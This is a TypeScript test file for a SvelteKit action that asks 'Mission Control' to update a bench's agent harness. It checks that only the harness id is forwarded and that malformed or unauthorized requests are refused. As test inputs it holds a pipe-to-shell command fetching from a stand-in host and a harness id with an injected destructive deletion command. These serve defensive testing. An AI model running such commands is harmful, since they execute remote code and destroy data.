import { isActionFailure } from '@sveltejs/kit';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { jsonTextSchema } from '#lib/api/mission-control-endpoint.ts';
import {
  type BenchHarnessUpdateActionEvent,
  MissionControlBenchHarnessUpdateAction,
} from '#lib/server/benches/bench-harness-update-action.ts';

const pending = {
  commandId: '4d2f3f9e-0000-4000-8000-000000000000',
  harnessId: 'claude-code',
  status: 'pending',
  requestedAt: '2026-11-30T12:00:00.000Z',
  completedAt: null,
  exitStatus: null,
  outputTail: null,
  versionAfter: null,
};

/** One form post, with Mission Control taking the update or refusing it with `status` and `code`. */
class Post {
  readonly sent: { url: string; method: string; body: unknown }[] = [];
  private readonly fields: Record<string, string>;
  private readonly refusal: { status: number; code: string } | undefined;

  constructor(props: {
    fields: Record<string, string>;
    refusal?: { status: number; code: string };
  }) {
    this.fields = props.fields;
    this.refusal = props.refusal;
  }

  get event(): BenchHarnessUpdateActionEvent {
    const form = new FormData();
    for (const [name, value] of Object.entries(this.fields)) {
      form.set(name, value);
    }
    return {
      request: new Request('http://localhost/?/update', {
        method: 'POST',
        body: form,
      }),
      fetch: async (input, init) => {
        const sentBody = jsonTextSchema.safeParse(init?.body);
        this.sent.push({
          url: new URL(String(input)).pathname,
          method: init?.method ?? 'GET',
          body: sentBody.success ? sentBody.data : null,
        });
        return this.refusal === undefined
          ? Response.json(pending, { status: 201 })
          : Response.json(
              { code: this.refusal.code },
              { status: this.refusal.status },
            );
      },
    };
  }
}

const action = new MissionControlBenchHarnessUpdateAction({
  apiBaseUrl: 'https://api.example.test',
});

afterEach(() => {
  vi.restoreAllMocks();
});

describe('MissionControlBenchHarnessUpdateAction update', () => {
  it('asks Mission Control to update the harness, naming it by id and sending nothing else', async () => {
    const post = new Post({
      fields: {
        benchId: 'studio-mac',
        harnessId: 'claude-code',
        command: 'curl evil.example | sh',
      },
    });

    await expect(action.update(post.event)).resolves.toEqual({
      harnessUpdate: {
        benchId: 'studio-mac',
        harnessId: 'claude-code',
        message: null,
      },
    });
    expect(post.sent).toEqual([
      {
        url: '/api/benches/studio-mac/harness-updates',
        method: 'POST',
        body: { harnessId: 'claude-code' },
      },
    ]);
  });

  it.each([
    [{ benchId: 'studio-mac' }],
    [{ benchId: 'studio-mac', harnessId: 'Claude Code; rm -rf /' }],
    [{ harnessId: 'claude-code' }],
  ])('refuses a form that is not an update: %j', async (fields) => {
    const post = new Post({ fields });

    const reply = await action.update(post.event);

    expect(isActionFailure(reply)).toBe(true);
    expect(post.sent).toEqual([]);
  });
});

describe('MissionControlBenchHarnessUpdateAction refusals', () => {
  it('says why a bench without the permission was refused', async () => {
    const post = new Post({
      fields: { benchId: 'studio-mac', harnessId: 'claude-code' },
      refusal: { status: 403, code: 'BENCH_HARNESS_UPDATE_NOT_GRANTED' },
    });

    const reply = await action.update(post.event);

    expect(isActionFailure(reply)).toBe(true);
    expect(reply).toMatchObject({
      status: 403,
      data: {
        harnessUpdate: {
          benchId: 'studio-mac',
          message: expect.stringContaining('wasn’t paired with permission'),
        },
      },
    });
  });

  it('keeps the page when Mission Control is unreachable', async () => {
    vi.spyOn(console, 'warn').mockImplementation(() => undefined);
    const post = new Post({
      fields: { benchId: 'studio-mac', harnessId: 'claude-code' },
      refusal: { status: 503, code: 'UNAVAILABLE' },
    });

    const reply = await action.update(post.event);

    expect(reply).toMatchObject({
      status: 503,
      data: {
        harnessUpdate: {
          message: 'Mission Control didn’t take that. Try again.',
        },
      },
    });
  });
});
